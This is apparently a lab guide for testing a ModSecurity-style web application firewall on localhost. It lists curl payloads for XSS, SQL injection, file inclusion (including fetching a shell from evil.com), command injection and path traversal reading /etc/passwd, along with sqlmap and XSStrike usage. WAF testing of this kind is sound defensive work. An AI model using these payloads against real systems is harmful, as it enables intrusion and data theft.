# Lab 3: Attack Simulation & Testing

## Overview

This lab focuses on simulating real-world attacks to test WAF effectiveness and understand how different attack techniques work.

## Prerequisites

- Completed [Lab 1: WAF Setup](../01-waf-setup/)
- Docker environment running
- curl or similar HTTP client

## Warning

> **IMPORTANT**: Only test against systems you own or have explicit permission to test. Unauthorized scanning/testing is illegal.

---

## Attack Categories

### 1. Cross-Site Scripting (XSS)

#### Reflected XSS

```bash
# Basic script injection
curl "http://localhost:8080/?q=<script>alert('XSS')</script>"

# Event handler injection
curl "http://localhost:8080/?q=<img src=x onerror=alert(1)>"

# SVG injection
curl "http://localhost:8080/?q=<svg onload=alert(1)>"
```

#### Stored XSS

```bash
# POST-based stored XSS (if form exists)
curl -X POST "http://localhost:8080/comment" \
  -d "comment=<script>alert(document.cookie)</script>"
```

#### DOM-based XSS

```bash
# URL-based DOM XSS
curl "http://localhost:8080/?q=javascript:alert('XSS')"
```

---

### 2. SQL Injection

#### Union-based SQLi

```bash
# Basic UNION
curl "http://localhost:8080/?id=1 UNION SELECT NULL--"

# Multi-column UNION
curl "http://localhost:8080/?id=1 UNION SELECT username,password FROM users--"
```

#### Boolean-based SQLi

```bash
# Authentication bypass
curl "http://localhost:8080/login" \
  -d "username=admin' OR '1'='1&password=any"

# True/false test
curl "http://localhost:8080/?id=1 AND 1=1"
curl "http://localhost:8080/?id=1 AND 1=2"
```

#### Time-based Blind SQLi

```bash
# MySQL SLEEP
curl "http://localhost:8080/?id=1 AND SLEEP(5)--"

# PostgreSQL pg_sleep
curl "http://localhost:8080/?id=1; SELECT pg_sleep(5)--"
```

---

### 3. Local File Inclusion (LFI)

```bash
# Basic traversal
curl "http://localhost:8080/?file=../../etc/passwd"

# Null byte injection
curl "http://localhost:8080/?file=../../etc/passwd%00.txt"

# Base64 encoded
curl "http://localhost:8080/?file=Li4vLi4vLi4vZXRjL3Bhc3N3ZA=="
```

---

### 4. Remote File Inclusion (RFI)

```bash
# Basic RFI
curl "http://localhost:8080/?page=http://evil.com/shell.txt"

# With protocol detection bypass
curl "http://localhost:8080/?page=htt://evil.com/shell.txt"
```

---

### 5. Command Injection

```bash
# Semicolon injection
curl "http://localhost:8080/?cmd=;ls"

# Pipe injection
curl "http://localhost:8080/?cmd=|cat /etc/passwd"

# Backtick injection
curl "http://localhost:8080/?cmd=\`whoami\`"
```

---

### 6. Path Traversal

```bash
# Unix traversal
curl "http://localhost:8080/?file=../../../etc/passwd"

# Windows traversal
curl "http://localhost:8080/?file=..\\..\\..\\windows\\system32\\config\\sam"

# Double encoding
curl "http://localhost:8080/?file=%252e%252e%252fetc%252fpasswd"
```

---

## Automated Testing

### Using the Test Script

```bash
# Run all tests
./test-waf.sh --all

# Run specific category
./test-waf.sh --xss
./test-waf.sh --sqli
./test-waf.sh --rce
./test-waf.sh --lfi

# Run with verbose output
./test-waf.sh --all --verbose

# Generate report
./test-waf.sh --all --report
```

### Expected Results

| Attack Type | WAF Response | Log Entry |
|-------------|--------------|-----------|
| XSS | 403 Forbidden | "XSS Attack Detected" |
| SQLi | 403 Forbidden | "SQL Injection Detected" |
| LFI | 403 Forbidden | "Path Traversal Detected" |
| RFI | 403 Forbidden | "RFI Attempt Detected" |
| RCE | 403 Forbidden | "Command Injection Detected" |

---

## Analysis & Reporting

### Check Blocked Attacks

```bash
# View audit log
tail -f /var/log/modsec_audit.log

# Count by category
grep -c "msg:'XSS" /var/log/modsec_audit.log
grep -c "msg:'SQLi" /var/log/modsec_audit.log
grep -c "msg:'RCE" /var/log/modsec_audit.log
```

### Generate Report

```bash
# Use log analyzer
python ../../tools/log-analyzer.py \
  --log-file /var/log/modsec_audit.log \
  --output report.json

# Convert to HTML
python ../../tools/log-analyzer.py \
  --log-file /var/log/modsec_audit.log \
  --format html \
  --output report.html
```

---

## Payloads Collection

Detailed payloads are in the `payloads/` directory:

| File | Description |
|------|-------------|
| `xss-payloads.txt` | Comprehensive XSS payloads |
| `sqli-payloads.txt` | SQL injection payloads |
| `rce-payloads.txt` | Command injection payloads |
| `lfi-payloads.txt` | LFI/RFI payloads |
| `bypass-payloads.txt` | Encoding bypass techniques |

---

## Understanding Results

### Successful Blocks

If WAF is blocking attacks correctly, you should see:

```
HTTP/1.1 403 Forbidden
Server: nginx
Content-Type: text/html

<html>
<body>
<h1>403 Forbidden</h1>
<p>Request denied by security policy.</p>
</body>
</html>
```

### Bypasses

If an attack succeeds (returns 200), the WAF has a gap. Document:

1. The payload that bypassed
2. The expected detection method
3. Possible rule updates

### False Positives

If legitimate requests are blocked:

1. Identify the blocked request
2. Check the matched rule
3. Create exception or tune rule

---

## Next Steps

1. Review [WAF-BYPASS-TECHNIQUES.md](../../docs/WAF-BYPASS-TECHNIQUES.md)
2. Analyze [OWASP CRS Rules](../../analysis/owasp-crs-rules/)
3. Create custom rules in [Lab 02](../02-custom-rules/)

---

## External Tools

### SQLMap (SQL Injection Testing)

```bash
# Basic scan
sqlmap -u "http://localhost:8080/?q=test"

# With cookies
sqlmap -u "http://localhost:8080/" --cookie="session=abc123"

# Level/risk options
sqlmap -u "http://localhost:8080/" --level=5 --risk=3
```

### XSStrike (XSS Testing)

```bash
# Basic scan
xsstrike -u "http://localhost:8080/?q=test"

# DOM scanning
xsstrike -u "http://localhost:8080/" --dom

# With threading
xsstrike -u "http://localhost:8080/" --threads 5
```

### Wafw00f (WAF Detection)

```bash
# Detect WAF
wafw00f http://localhost:8080

# Verbose output
wafw00f -v http://localhost:8080
```

---

## Learning Objectives

After this lab, you should understand:

- [ ] How different attack types work
- [ ] WAF detection mechanisms
- [ ] Common bypass techniques
- [ ] Log analysis for security monitoring
- [ ] How to test WAF effectiveness
- [ ] Documentation of findings

---

## Reference

- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [PayloadAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
